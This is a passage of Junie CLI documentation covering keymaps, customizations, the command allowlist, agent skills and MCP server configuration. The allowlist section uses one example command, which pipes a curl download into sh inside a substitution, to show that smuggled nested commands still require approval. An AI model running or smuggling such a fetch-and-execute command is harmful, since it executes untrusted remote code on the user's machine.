6. After the save succeeds, capture returns to browsing with row, shortcut position, and scroll position preserved. Validation errors and status notices appear in a fixed status line below the table so rows never jump.

While browsing the table:

- **Remove shortcut**: press `Ctrl+X` to remove the highlighted shortcut (required actions such as `global.quit` and `input.submit` must keep at least one shortcut).
- **Restore default**: press `Ctrl+R` to remove your diff overrides for the selected action and restore the active keymap's default shortcuts.
- **Clear search / back**: press `Esc` to clear a non-empty search query; when the query is empty, `Esc` returns to `/settings`.

The separate **Restore All Defaults** footer action below the table divider (reached with `Tab` / `Shift+Tab` from anywhere, or by pressing `Down` past the last shortcut row) shows how many shortcuts are customized and asks for confirmation in the status area below it before clearing your overrides in `~/.junie/keybindings.json` while keeping your selected **Keymap**.

Shortcuts that cannot be reported by the current Legacy terminal protocol (such as `Cmd+*`, `Shift+Enter`, `Ctrl+Enter`, `Ctrl+M`, `Ctrl+I`, `Ctrl+H`, `Ctrl+Z`, `Ctrl+Shift+<key>`, and `Ctrl+<digit>`) appear subtly dimmed in **Edit Keymap** and show an inactive-protocol notice in the status line when highlighted.

### Syntax, conflicts, and validation

See [Configurable actions](Slash-commands.md#configurable-actions) for the context keys and action names used in keymap files.

Combine modifiers (`ctrl`, `alt`, `shift`, `super`, `hyper`, `meta`) with ASCII keys or named keys (`enter`, `tab`, `escape`, `backspace`, `delete`, `insert`, `space`, `up`, `down`, `left`, `right`, `home`, `end`, `pageup`, `pagedown`, `f1`–`f12`). Aliases `control` (`ctrl`), `option`/`opt` (`alt`), and `cmd`/`command` (`super`) are accepted; saved bindings use canonical tokens.

- If `keybindings.json` changes before the shortcut editor saves an edit, Junie CLI keeps the file on disk. Review the updated shortcuts and retry your edit.
- **Edit Keymap** checks for conflicts within the action's context and across `Global`, `Chat`, `Prompt Input`, and `Viewport Scroll`, which can be active together. `Text Selection` is checked separately, so its shortcuts can take priority while text is selected.
- Multiple keys can bind to the same action in one context in explicit array priority order (replacing an existing binding preserves its priority position); reverse-lookup hints automatically skip chords unsupported by the current terminal protocol (`Super`/`Hyper`/`Meta`, `Shift+Enter`, `Ctrl+Enter`, `Ctrl+H/I/M/Z`, `Ctrl+Shift+<char>`, `Ctrl+<digit>`, and macOS `Ctrl+Backspace` under Legacy) and display the first supported binding (updating live if Kitty keyboard protocol support is detected asynchronously after startup).
- Malformed JSON, unknown contexts, unknown action names, invalid key specs, duplicate bindings within the same context and file, missing preset IDs, or attempts to unbind required actions (`global.quit`, `input.submit`) never crash Junie CLI: valid defaults remain active and concise startup warnings are surfaced.

### Terminal limitations and capture feedback

On macOS, the editor and shortcut hints display `option` for `alt` and `cmd` for `super`; saved bindings use portable tokens (`alt`, `super`).
Terminal emulators, operating systems, or multiplexers may intercept or normalize certain combinations before Junie CLI receives them. When a terminal reports modifier-only presses, the active cell shows neutral partial feedback (such as `ctrl + shift +`); otherwise it stays at `Recording…` until a completed combination arrives. On macOS, if pressing `Option` + a letter produces a composed character (such as `∫` or `ø`) instead of `Alt+<letter>`, capture displays inline guidance to enable **Use Option as Meta** in your terminal settings. Lock-only and key-release reports are ignored.

## Customizations (`customizations.json`)

For personal prompt overrides and low-level tuning keys separate from `config.json` and `settings.json`, you can create `~/.junie/customizations.json`.
Junie CLI never creates or modifies this file automatically, and it never loads a project-local `.junie/customizations.json`.

When a customization key maps to a parameter that can also be set via CLI flags or environment variables, it has the lowest override priority:

1. Command-line flags
2. Environment variables
3. `~/.junie/customizations.json`
4. Built-in defaults

The file is a flat JSON object containing primitive values (`string`, `boolean`, or `number`). Unknown keys or entries with incompatible value types are ignored with a warning in the logs.

| Key | Type | Description |
|---|---|---|
| `task.title.instructions` | `string` | Replaces the default task title summarization instructions used for automatic session/task titles and `/title`. Ignored when blank. |

```json
{
  "task.title.instructions": "Return a concise 2-4 word title (max 32 chars). Front-load ticket IDs if present. Return ONLY the title."
}
```

## Example configuration file

```json
{
  "model": "sonnet",
  "effort": "high",
  "provider": "anthropic",
  "brave": false,
  "flags": [],
  "mcp-locations": ["./mcp", "./shared/mcp"],
  "mcp-default-locations": true,
  "skill-locations": ["./skills"],
  "skill-default-locations": true,
  "command-locations": ["./commands"],
  "command-default-locations": true,
  "agent-locations": ["./agents"],
  "agent-default-locations": true,
  "model-locations": ["./models"],
  "model-default-locations": true,
  "auto-update": true,
  "guidelines-location": "./team-guidelines.md",
  "byok": {
    "anthropic": "sk-ant-...",
    "openai": "sk-..."
  },
  "proxies": [
    {
      "name": "my-proxy",
      "kind": "Ingrazzio",
      "api-url": "https://my-ingrazzio-instance.example.com",
      "headers": ["X-Custom-Header: value"]
    }
  ],
  "hooks": {
    "SessionStart": [
      {
        "matcher": "startup",
        "hooks": [
          { "type": "command", "command": "aws sso login --profile dev" }
        ]
      }
    ]
  }
}
```

## How configuration combines with other features

Configuration files control discovery for several other Junie CLI features:

* [MCP configuration](Junie-CLI-MCP-configuration.md)
* [Agent skills](Agent-Skills.md)
* [Custom slash commands](Custom-slash-commands.md)
* [Custom LLM models](Custom-LLM-models.md)
* [Guidelines and memory](Guidelines-and-memory.md)
* [Hooks](Junie-CLI-hooks.md)

For the exact command-line flags, see [CLI reference](Parameters.md).

#### Action Allowlist

# Add commands to Action Allowlist

If [brave mode](Junie-CLI.md#brave-mode) is not explicitly enabled, Junie CLI will ask for user approval before 
running terminal commands, MCP tools, and other [types of actions](Action-Allowlist.md#types-of-action-allowlist-rules) 
that are considered to be sensitive by the coding agent.

You can manually add or remove allowed commands by editing the `~/.junie/allowlist.json` file.

There are five types of actions that can be allowed with the `allowlist.json` file:

* `fileEditing`: editing protected files inside the active project directory where Junie CLI is launched (such as build scripts like `pom.xml` or `build.gradle.kts`, and hidden or configuration files). Rules in `fileEditing` only match paths canonically inside the active project directory; pre-existing or manual entries pointing outside the current project directory do not authorize outside-project edits.
* `executables`: running terminal commands, including execution of tests, running apps, or build actions.
* `mcpTools`: usage of Model Context Protocol (MCP) tools.
* `readOutsideProject`: reading files outside the current project directory where Junie CLI is launched (approving file reads never grants write permission).
* `readSecretFile`: reading files that may contain secrets.

> Modifying or creating files outside the active project directory always prompts with `"Allow for session"` options. Outside-project write approvals apply only for the current session and are never saved to `~/.junie/allowlist.json`.

An example `allowlist.json` file looks as follows:

```json
{
  "defaultBehavior": "ask",
  "allowReadonlyCommands": true,
  "rules": {
    "fileEditing": {
      "rules": [
        {
          "prefix": "src/main/kotlin/", // The path is relative to the current project directory. For absolute paths, start with `/`.
          "action": "allow"
        }
      ]
    },
    "executables": {
      "rules": [
        {
          "prefix": "git",
          "action": "allow"
        },
        {
          "pattern": "grep **",
          "action": "allow"
        },
        {
          "pattern": "npm [iur]*",
          "action": "ask"
        }
      ]
    },
    "mcpTools": {
      "rules": [
        {
          "prefix": "github-server:",
          "action": "allow"
        }
      ]
    },
    "readOutsideProject": {
      "rules": [
        { 
          "pattern": "/etc/**", 
          "action": "ask"
        }
      ]
    }
  }
}
```

Each rule must specify either a `prefix` or a `pattern`, along with an `action` (`allow` or `ask`).
Select the appropriate action type and edit its `rules` array:

| Field     | Description                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                 |
|-----------|---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------|
| `prefix`  | Set a literal string to match values that start with it. For terminal commands in `executables`, `prefix` matches whole whitespace-separated tokens unless the prefix itself ends with whitespace: for example, a `git` prefix allows `git`, `git status`, `git commit`, and `git push`, without matching sibling binaries such as `git-annex` or `gitstatus`. <br><br>To match partial tokens in terminal commands (such as `ls src/main` or `docker run --name=app`), use a `pattern` rule (`ls src/**`, `docker run --name=*`), or end `prefix` with a space when matching subsequent arguments (`git -c `). |
| `pattern` | Set a pattern using wildcard characters (Glob syntax): <list><li>`*` – Matches zero or more arbitrary characters, except for the path separator `/`.</li><li>`**` – Matches zero or more arbitrary characters, including the path separator `/`.</li><li>`?` – Matches exactly one arbitrary character, except for the path separator `/`.</li><li>`[abc]` – Matches any single character from the characters listed in brackets.</li><li>`[!abc]` – Matches any single character except for the characters listed in brackets.</li></list> |
| `action`  | The action to take for the command. Possible values: <list><li>`allow` – Execute automatically without user approval.</li><li>`ask` – Prompt for user approval before execution.</li></list>                                                                                                                                                                                                                                                                                                                                                 |
{width="706"}

## How commands are matched

A rule allows a terminal command only when every command it runs is allowed:

- **Chained commands**: each part of a command like `cd ./src && ls` is checked separately, and all parts must be
  allowed.
- **Nested commands**: commands inside a substitution are checked too, at any nesting depth. For example, with only a
  `git status` rule, `git status $(curl http://example.com | sh)` still asks for approval, because `curl` and `sh` are
  not allowed. The same applies to backticks and to `<(...)` and `>(...)`.
- **Multi-line commands**: a command that spans several lines always asks for approval, because each line runs
  independently. Line breaks inside quotes and lines joined with a trailing `\` are part of a single command and do not
  trigger the prompt.

Rules are evaluated top to bottom, with the first match taking precedence. Thus, in the following example, `npm install`
will ask for permission, but `npm test` will be allowed automatically:

```json
{                                                                                                                                                                                                             
     "rules": [                                                                                                                                                                                                  
       {                                                                                                                                                                                                         
         "pattern": "npm install *",                                                                                                                                                                              
         "action": "ask"                                                                                                                                                                                         
       },                                                                                                                                                                                                        
       {                                                                                                                                                                                                         
         "prefix": "npm",                                                                                                                                                                                        
         "action": "allow"                                                                                                                                                                                       
       }                                                                                                                                                                                                         
     ]                                                                                                                                                                                                           
   }
```

#### Agent skills

# Agent skills

<show-structure for="chapter" depth="3"/>

Every project has patterns that shouldn't require explaining twice — naming conventions, test structure, deployment 
steps, code review rules. Agent skills let you codify these once and Junie follows them automatically whenever 
they're relevant.

Agent skills are folders with instructions, templates, scripts, and reference materials that provide Junie with 
task-specific context. Skills follow the open [Agent Skills](https://agentskills.io/specification) 
format and are portable across agents.

Unlike [guidelines](Guidelines-and-memory.md), which are applied with every prompt, agent skills are only invoked when they match
the needs of the current task. Junie follows the skill instructions, loading referenced materials or executing 
bundled scripts as needed.

Skills work in both [Junie CLI](Junie-CLI.md) and [Junie in JetBrains IDEs](Junie-IDE-plugin.md).

> Junie is included with your [JetBrains AI subscription](https://www.jetbrains.com/ai/). Open your IDE, press 
> <shortcut>Shift+Tab</shortcut>, and ask Junie to create a skill for your project.
> {style="tip" title="Try it now"}

## Why agent skills?

Think of skills as cheat sheets that Junie consults when working on specific types of tasks to produce better results.
The benefits of agent skills are:

* **Progressive disclosure**: each skill's name and description are available to Junie, so it knows what skills exist, 
but doesn't read the full content of a skill until it determines its relevance to the task.
* **Instructions with attached files**: instructions are bundled with reference materials such as templates or 
assets, so Junie has all the context it needs to complete the task.  
* **Portability**: if your project already has skill folders from other agents (`.cursor/skills/`, `.claude/skills/`, 
or `.codex/skills/`), Junie CLI will detect them and suggest importing into Junie's `.junie/skills/` directory.

## What you can do with skills

Here are real examples of what teams build with skills:

| Skill                 | What it does                                                                                            |
|-----------------------|---------------------------------------------------------------------------------------------------------|
| API scaffolding       | Creates REST endpoints with validation, tests, and OpenAPI docs that follow your project's conventions. |
| Code review           | Catches null safety issues, naming violations, and anti-patterns against your team's style guide.       |
| Database migration    | Generates Flyway or Liquibase scripts that follow your existing migration patterns.                     |
| Test coverage         | Identifies untested paths and generates tests matching your project's existing test style.              |
| CI/CD pipeline        | Builds GitHub Actions or GitLab CI configs that follow your deployment conventions.                     |
| Component templates   | Scaffolds UI components with your team's file structure, naming, and boilerplate.                       |
{width="706"}

Each skill is a folder you can check into version control and share across your team.


## How Junie CLI uses skills

Junie CLI invokes agent skills *automatically*. It scans the skill folders (see [Skill location](#skill-location)) 
and selects the skills that are relevant to the current task.

You can also invoke a skill *explicitly*:

* **As a slash command**: every enabled skill is advertised as a `/<skill-name>` command. Run `/<skill-name>` to 
  apply that skill to your task directly.
* **As a prompt reference**: type `$<skill-name>` inside your prompt to reference a skill. As you type `$`, Junie CLI 
  suggests matching skills you can insert.

Disabled skills are excluded from automatic selection, from the `/<skill-name>` commands, and from the `$` suggestions, 
and their instructions are not added to Junie's context. See [Manage skills with `/skills`](#manage-skills-with-skills).

### Skill location

By default, Junie CLI loads skill folders from two primary locations:

* **Project scope**: `<projectRoot>/.junie/skills/<skill-name>/`. 

  Skills in this folder are available only in the current 
   project but can be checked into version control and shared across all team members. 
    
* **User scope**: `~/.junie/skills/<skill-name>/` on macOS/Linux or `%\USERPROFILE%\.junie\skills\<skill-name>\` on Windows. 

  Skills in this folder are available globally across all projects on your machine while remaining private to your user account.

These two locations are not exhaustive. Junie CLI also loads skills from:

* **`.agents/skills/` directories**: `<projectRoot>/.agents/skills/` (in a trusted project) and `~/.agents/skills/`, 
  so skills shared through the cross-agent `.agents` convention are picked up as well.
* **Extension-provided skills**: skills bundled with any installed [extension](Junie-CLI-Extensions.md).
* **Custom folders**: any folders you add with the `--skill-location` option or the `skill-locations` field in 
  `config.json`. See [Skill locations and configuration](#skill-locations-and-configuration).
* **Built-in skills**: skills bundled with Junie CLI itself.

The default project and user locations — including the `.agents/skills/` directories — can be disabled with 
`--skill-default-locations false`. Custom folders, extension skills, and built-in skills remain available.

[//]: # (> The default user-level path can be changed by setting the `JUNIE_HOME` environment)
[//]: # (> variable. In that case, skills are loaded from `$JUNIE_HOME/skills/` &#40;macOS/Linux&#41; or `%\JUNIE_HOME%\skills\` &#40;Windows&#41;.)

> If a project-level (`<projectRoot>/.junie/skills/<skill-name>/`) and a user-level (`~/.junie/skills/<skill-name>/`) 
> skills share the same name, the project-level skill takes precedence and the user-level skill is ignored.
> {style="note" title="Scope priority"}

[//]: # (When you add or update skills, Junie CLI notifies you at the start of the next session.)

### Skill directory structure

Each skill lives in its own folder under the `.junie/skills` directory:

```
.junie/skills/
├── my-skill/
│   ├── SKILL.md              # Required: Main skill documentation
│   ├── scripts/              # Optional: Executable scripts
│   │   └── setup.sh
│   ├── templates/            # Optional: Code or doc templates
│   │   └── component.kt
│   └── checklists/           # Optional: Detailed checklists
│       └── review.md
├── another-skill/
│   └── SKILL.md
```

- The `SKILL.md` file is **required**. A folder without it is not recognized as a skill.
- Subdirectories are optional and can contain any supporting files (checklists, scripts, templates, etc.) that Junie CLI
  can read when needed.

### `SKILL.md` format

The `SKILL.md` file uses Markdown with a YAML frontmatter header:

```Markdown
---
name: my-skill-name
description: A short description of what this skill provides
---

# My Skill Name

Use this skill when [describe when Junie should use this skill].

## Key Principles
- Principle 1
- Principle 2

## Guidelines
- Guideline 1
- Guideline 2

## Examples

[Include code examples, patterns, or references to project files]

## Checklist

See `checklists/review.md` for a detailed checklist.
```

#### Frontmatter fields

| Field         | Type   | Required | Description                                                                                    |
|---------------|--------|----------|------------------------------------------------------------------------------------------------|
| `name`        | String | **Yes**  | A unique identifier for the skill.                                                             |
| `description` | String | No       | A short summary that Junie CLI can use to determine the skill's relevance to the current task. |
{width="706"}

> If `description` is not provided in the frontmatter, Junie CLI extracts the first paragraph of the body content
> as the description. If the body is also empty or contains only headings, the skill will fail to load.
> For best results, always provide an explicit `description`. Accurate description helps Junie CLI trigger the skill at the right time.
> {style="note" title="Description fallback"}

#### Body content

The body (everything after the closing `---`) is the main skill documentation, which should contain actionable 
instructions that Junie CLI should follow along with the paths to relevant project files, templates, or additional 
materials within the skill folder.

## Manage skills with `/skills`

Use the `/skills` command to see every skill Junie CLI has discovered and to turn individual skills on or off.

* In the interactive TUI, `/skills` opens a management screen. Search skills by name or description and press 
  <shortcut>Enter</shortcut> or <shortcut>Space</shortcut> to enable or disable the selected skill.
* In ACP clients, `/skills` (with no arguments) re-scans the skill directories and prints a listing grouped into 
  **Enabled** (each shown with the `/<skill-name>` command you can use to invoke it), **Disabled**, and **Errors** 
  (skill folders that failed to load, with the reason). To enable or disable a skill, pass its name and the action:

  ```text
  /skills <skill-name> enable
  /skills <skill-name> disable
  ```

Disabling a skill is persistent — the choice is remembered across sessions. A disabled skill is filtered out of 
Junie's context and no longer appears as a `/<skill-name>` command or a `$<skill-name>` suggestion until you enable it again.

## Skill locations and configuration

By default, Junie CLI searches the [default skill locations](#skill-location). You can control this discovery with 
the following command-line options:

| Option | Default | Description |
|---|---|---|
| `--skill-default-locations` | `true` | Enable or disable adding skills from the default locations (per user / per project). |
| `--skill-location <path>` | — | Additional folder where skills should be found. Can be specified multiple times. |

You can set the same values in the `config.json` file:

| Field | Description |
|---|---|
| `skill-locations` | Extra folders where Junie should search for agent skills. |
| `skill-default-locations` | Enable or disable the default skill locations. |

For more about configuration files, see [config.json](Junie-CLI-configuration.md).

## Adding a skill

### Prompt Junie to add a skill

The easiest way to add a skill is to ask Junie to create it for you. Describe what you want the skill to cover, 
and Junie will generate the skill folder, `SKILL.md`, and any supporting files.
Junie writes the skill's Markdown files without confirmation and asks before it creates or changes other supporting 
files, such as scripts.

<procedure>

**Example prompt:**

Create a skill that enforces our API design conventions: all REST endpoints must use kebab-case URLs, return JSON
responses wrapped in a `{ data, error }` envelope, and include request validation using our shared `ValidationUtils`
class. Add a checklist for reviewing new endpoints.

</procedure>

You can also create skills on the fly from your current task if the guidelines or patterns Junie followed 
could be reused in future tasks.

<procedure>

**Example prompt:**

The conventions we've been following for database migrations in this task are useful — create a skill from them so we
follow the same approach next time.

</procedure>

### Create your own skill

1. Create a `.junie/skills/` directory.

2. Add a skill folder to the `.junie/skills/` directory.

3. Add a `SKILL.md` file to the skill folder.

```Markdown
---
name: my-new-skill
description: Provides guidelines for [specific domain or task]
---

# My New Skill

Use this skill when [describe the trigger conditions].

## Key Principles

- [Actionable principle 1]
- [Actionable principle 2]

## Guidelines

- [Specific guideline with examples]
- [Reference to project files: `path/to/relevant/file.kt`]

## Code Patterns

    ```kotlin
    // Example of the preferred pattern
    fun example() {
        // ...
    }
    ```
## Additional Resources

- See `checklists/my-checklist.md` for a detailed checklist.
- Run `scripts/setup.sh` to configure the environment.
```
{collapsible="true" default-state="collapsed" collapsed-title=".junie/skills/my-new-skill/SKILL.md"}

4. (Optional) Add supporting files to the skill folder.

    If your skill needs additional resources, create subdirectories with supporting files.

5. Verify that the skill loads. 

    Run the `/skills` command to list available skills and confirm your new skill appears. 
    See [Manage skills with `/skills`](#manage-skills-with-skills).

[//]: # (Start a new Junie session. You should see a notification that a new skill was detected.)

### Add skills from public repositories

You can import skills shared by the community or your organization by copying them from public Git repositories into
your skills directory.

<tabs>
<tab title="macOS/Linux">

```bash
# Clone the repo (or download just the skill folder)
git clone https://github.com/JetBrains/skills.git /tmp/junie-skills

# Copy a specific skill to your project
cp -r /tmp/junie-skills/spring-kotlin-code-review .junie/skills/

# Or copy to your global skills for use across all projects
cp -r /tmp/junie-skills/spring-kotlin-code-review ~/.junie/skills/

# Clean up
rm -rf /tmp/junie-skills
```
</tab>

<tab title="Windows">

```powershell
# Clone the repo (or download just the skill folder)
git clone https://github.com/JetBrains/skills.git $env:TEMP\junie-skills

# Copy a specific skill to your project
Copy-Item -Recurse -Force $env:TEMP\junie-skills\spring-kotlin-code-review .junie\skills\

# Or copy to your global skills for use across all projects
Copy-Item -Recurse -Force $env:TEMP\junie-skills\spring-kotlin-code-review "$env:USERPROFILE\.junie\skills\"

# Clean up
Remove-Item -Recurse -Force $env:TEMP\junie-skills
```
</tab>
</tabs>

>Junie modifies your code and executes scripts, so it's important to make sure that the skills it uses are safe.
>Treat third-party skills with the same caution as you would with any third-party code you add to your project:
>
>* Only use skills from sources you trust.
>* Read the `SKILL.md` file and all supporting files carefully.
>* Prefer pinning to a specific commit or tag rather than pulling from a branch that may change.
> 
{title="Always review skills from external sources before using them" style="warning"}

## Best practices

* Be specific and actionable, and provide as many details as possible. 

  Avoid vague instructions like *Write good tests*. Instead, prefer:
  
  ```markdown
  Use the AAA pattern (Arrange, Act, Assert). 
  One assertion concept per test. 
  Use fakes instead of mocking libraries.
  ```

* Include examples and show the exact patterns you want Junie to follow. 
Skills with code examples are significantly more effective. 

* Reference project files. Point Junie to existing code that exemplifies the desired patterns:

    ```markdown
    See `src/test/kotlin/com/example/MyServiceTest.kt` for a reference 
    test implementation.
    ```

* Keep it focused. Each skill should cover one domain or concern. Don't create a single monolithic skill that covers 
everything – create multiple focused skills instead.

* Use subdirectories for complex skills. If a skill has extensive documentation, break it into multiple files:
    - Main `SKILL.md` provides an overview and links to sub-documents.
  - `checklists/` for step-by-step verification lists.
  - `scripts/` for automation scripts Junie can execute.
  - `templates/` for boilerplate code Junie can use as starting points.

* Write a clear description. The `description` field is what Junie uses to decide whether a skill is relevant.
Although the field is optional (Junie CLI can extract a description from the body content), providing an explicit 
`description` is recommended so Junie can match the skill to the right tasks without ambiguity.

## Troubleshooting

<procedure collapsible="true" default-state="collapsed" title="Junie not using a skill">

- Junie selects skills based on task relevance. If a skill isn't being used, it may not match the current task, 
or its description may be too vague or generic. Make sure the skill's `description` clearly communicates when it should be used.
- Try asking Junie to use a specific skill explicitly, for example: *Use the testing skill to write tests for this module.*
- Check for name conflicts: if a project-level and a user-level skills have the same name, the user-level skill will be skipped.
- Verify the [SKILL.md file format](#skill-md-format) is followed: proper YAML formatting (no tabs, correct indentation), 
the YAML frontmatter starts with `---`, contains at least the `name` field, and ends with `---`; 
if `description` is omitted, make sure the body contains at least one paragraph of text so Junie CLI can extract a description.
- Check file permissions and encoding (UTF-8) for file read errors.
</procedure>

## Example skill folder

Below is an example code review skill that contains the main `SKILL.md` file and a referenced checklist.

```
.junie/skills/code-review/
├── SKILL.md
└── checklists/
    └── kotlin.md
```

```Markdown
---
name: code-review
description: Provides guidelines and checklists for thorough Kotlin code reviews
---

# Code Review Skill

Use this skill when reviewing Kotlin code for quality, correctness, and maintainability.

## Review Priorities

1. **Correctness**: does the code do what it's supposed to?
2. **Error Handling**: are errors handled gracefully?
3. **Readability**: is the code easy to understand?
4. **Performance**: are there obvious performance issues?
5. **Testing**: are there adequate tests?

## Kotlin-specific checks

- Prefer `val` over `var`
- Use data classes for value objects
- Prefer early returns over nested `if` blocks
- Use sealed classes for restricted hierarchies

## Detailed Checklist

See `checklists/kotlin.md` for a comprehensive review checklist.
```
{collapsible="true" default-state="collapsed" collapsed-title=".junie/skills/code-review/SKILL.md"}

```Markdown
# Kotlin Code Review Checklist

## Naming
- [ ] Classes use PascalCase
- [ ] Functions and variables use camelCase
- [ ] Constants use SCREAMING_SNAKE_CASE

## Null Safety
- [ ] Avoid `!!` operator
- [ ] Use `?.let {}` or safe calls
- [ ] Nullable types are justified

## Error Handling
- [ ] Errors are handled gracefully
- [ ] Error propagation is clean and readable

## Testing
- [ ] New code has corresponding tests
- [ ] Edge cases are covered
- [ ] Tests follow AAA pattern
```
{collapsible="true" default-state="collapsed" collapsed-title=".junie/skills/code-review/checklists/kotlin.md"}

## What's next

- [Get started with Junie](Get-started-with-Junie.topic) — install Junie and run your first task.
- [Guidelines and memory](Guidelines-and-memory.md) — project-wide rules that apply to every prompt.
- [Junie CLI usage](Junie-CLI.md) — command reference and configuration.
- [Custom LLM models](Custom-LLM-models.md) — use your own models with BYOK.

#### MCP

<show-structure depth="3"/>

# Add and configure MCP servers

You can connect Junie CLI to external tools via Model Context Protocol (MCP).
To make MCP servers available to other agents in Air, see
[Configure shared MCP servers in JetBrains Air](#configure-shared-mcp-servers-in-jetbrains-air).

Junie CLI and the [standalone Junie IDE plugin](Junie-IDE-plugin.md#mcp-configuration) use the same MCP JSON format.
The files `.junie/mcp/mcp.json` and `~/.junie/mcp/mcp.json` apply only to Junie, including Junie in ACP sessions.

> Only connect MCP servers from sources you trust. Local (`stdio`) MCP servers execute commands on your machine with
> your user account permissions, and remote MCP servers receive tool inputs and session context. Review project-scoped
> MCP configurations carefully before trusting a repository.
> {style="warning" title="Only connect trusted MCP servers"}

The `/mcp` slash command shows the [list of configured MCP servers](#list-configured-mcp-servers) and the
[MCP Installation Assistant](#mcp-installation-assistant) to guide you through
adding, editing, or troubleshooting configs for MCP servers.

In ACP (Agent Client Protocol) clients, `/mcp` lists Junie-local MCP servers
(with runtime status and source) and any MCP servers the client passed for the session.
Use `/mcp <server>` to inspect the tools discovered for one server (quote the server name as `/mcp "authorize"` if a server is named `authorize`), or `/mcp authorize [<server>]` to complete OAuth sign-in in your browser for servers with **Authorization required** status.
Neither `/mcp` nor `/mcp <server>` edits the configuration.

Configure Junie-only servers in `.junie/mcp/mcp.json` or `~/.junie/mcp/mcp.json`, or use the interactive Junie CLI `/mcp` screen.
If a Junie-local server and a client-provided server have the same name, Junie uses its local configuration.

[//]: # (TODO: differentiation between inactive and failed statuses is not clear)

## Configure shared MCP servers in JetBrains Air {id="configure-shared-mcp-servers-in-jetbrains-air"}

Use Air settings to share MCP servers with Air agents that support the server's transport.

1. Open **Settings | AI | Air | MCP Servers**.
2. Select **Edit MCPs**.
3. Add the server to the `mcpServers` object in `~/.jetbrains/mcp/mcp.json`. Save the file.
4. Reload the list.
5. Make sure the server's checkbox is selected. Air turns on new servers by default.
6. Click **OK** to save the settings.
7. Start a new Air session.

Use `"command"` for a local `stdio` server or `"url"` for a remote HTTP server.
For HTTP servers, add `"headers"` if necessary and omit `"type"`. Do not use `"type": "remote"`.
For a JSON example, see [Air's MCP documentation](https://www.jetbrains.com/help/air/air-in-ides-extend-agent-capabilities.html#external-mcp-servers).

## MCP Installation Assistant

Junie's MCP Installation Assistant is an AI helper that streamlines and simplifies the process of adding new MCP servers.
It guides you through adding MCP servers from a registry of pre-configured servers or from scratch.

When adding a server from the registry, Junie CLI automatically configures the correct command or URL and prompts the user for 
any required secrets or environment variables.

When adding a server from scratch, it searches the [official MCP registry](https://registry.modelcontextprotocol.io/)
for the proper server configuration, prompts for parameters, env variables, secrets, or API tokens if needed, adds the server
configuration to the `mcp.json` file, and verifies the server startup.

![](mcp_installation_assistant.png){width=680}

### Add an MCP server

1. Use the `/mcp` command to open the MCP server configuration screen.

2. Press `Ctrl+A` to open and search the list of pre-configured MCP servers. 

    If the MCP server you need is not on the list, press `Ctrl+A` once again and follow Installation Assistant's prompts 
to set up the server configuration from scratch.

3. Select the server installation scope:

    * **Project scope**: MCP server configs are stored in the `.junie/mcp/mcp.json` file at the root of your project. This file
      can be checked into version control and shared across all team members.
        > For project-scope installations, avoid sharing secrets or sensitive environment variables 
      > if the `.junie/mcp/mcp.json` file is committed to version control. 
      > {title="Warning"}

    * **User scope**: user-scope MCP configs are stored in `~/.junie/mcp/mcp.json` and available across all projects
      on your machine while remaining private to your user account.

4. Select the server connection type:

    * **Remote**: connect to a hosted server via HTTP/HTTPS.

      Junie CLI connects to an MCP server hosted on a remote machine or service.

    * **Local**: run on your machine (Docker, npx, or binary).

      Junie CLI starts an MCP server instance locally, e.g.
      using the `npx` command or via Docker.

      In a trusted project, configured local servers start from the project root.
      In an untrusted project, user-scope servers can still start. Junie CLI runs
      them from an isolated directory or Junie Home outside the project. Relative
      paths in local server commands resolve from the server's working directory.

### OAuth authorization

Remote MCP servers that require OAuth authorization are added to the list of configured servers with 
an **Authorization required** status.

In the interactive Junie CLI, use MCP Installation Assistant to set up OAuth authorization:

1. Select the server on the list to open its configuration menu.

2. Select **→ Authorize** and then follow the steps to login in the respective server's browser page that opens.

3. Verify that the server's status has changed to **Active**.

In ACP clients such as JetBrains Air and AI Assistant, authorize a pending server in either of two ways:

* Run `/mcp authorize [<server>]` while idle to run browser OAuth directly without starting a model turn.
* Prompt Junie to use the server when the ACP client supports URL elicitation and runs on the same machine as the agent; Junie requests browser sign-in inline and continues using the server in the same turn.

OAuth credentials for remote MCP servers use an endpoint identity: `url`, custom `headers`, and `oauth` settings.
One authorization can serve projects, Git worktrees, and subagent directories with the same identity.

* **Project scope:** Deleting or editing a URL server preserves stored shared credentials. Junie cannot see all other projects and worktrees locally.
* **User scope:** Deleting a URL server or changing its endpoint identity can remove old credentials. Removal requires that no remaining server in any locally known scope, custom folder, or extension shares the old identity.
* Command credential cleanup is unchanged.

Legacy URL credentials migrate or are removed only when their exact old key matches the current project and server configuration.
Existing `protectedResource` and OAuth validation still applies.
Unknown legacy header ownership prevents migration or pruning across projects.
Once an owned legacy entry is promoted to the canonical endpoint key, the credential is shared normally.

## Add an MCP server from JSON configuration

To add a server only to Junie, edit `.junie/mcp/mcp.json` for the project or `~/.junie/mcp/mcp.json` for your user account.

The `mcp.json` file uses the following JSON structure:

```json
{
  "mcpServers": {
    "Context7": {
      "command": "npx",
      "args": ["-y", "@upstash/context7-mcp"],
      "env": {
        "ENV_VAR": "value"
      }
    },
    "RemoteServer": {
      "url": "https://mcp.example.com/v1",
      "headers": {
        "Authorization": "Bearer token"
      }
    }
  }
}
```
{collapsible="true" collapsed-title="mcp.json"}

Junie CLI imports manually added Junie configurations and enables them by default.
To verify that the server is available to Junie CLI and active, use the `/mcp` command.

### Request timeout

By default, Junie CLI waits up to 60 seconds for an MCP server to respond to a request. This limit applies to
every request to the server: the startup handshake, listing tools, and each tool call.
If a server needs more time, for example, for long-running tools or a slow first start via `npx` or Docker,
set the optional `timeout` field on that server in **milliseconds**:

```json
{
  "mcpServers": {
    "SlowServer": {
      "url": "https://mcp.example.com/v1",
      "timeout": 900000
    }
  }
}
```

The value must be between `1000` (1 second) and `3600000` (1 hour). Values outside this range are ignored,
a warning is logged, and the 60-second default is used. Note that the value is in milliseconds, not seconds:
`"timeout": 60` is rejected instead of being treated as one minute.

### OAuth callback port

By default, Junie CLI starts its local OAuth loopback callback server (`http://localhost:<port>/callback`) on the
first available port in `62345`–`62364`. If an OAuth provider requires a fixed pre-registered redirect port, set
the optional `oauth.callbackPort` integer field (`1`–`65535`):

```json
{
  "mcpServers": {
    "CustomOAuthServer": {
      "url": "https://mcp.example.com/v1",
      "oauth": {
        "clientId": "your-client-id",
        "callbackPort": 8080
      }
    }
  }
}
```

* Values outside `1`–`65535` are ignored, a warning is logged, and Junie uses the default port range.
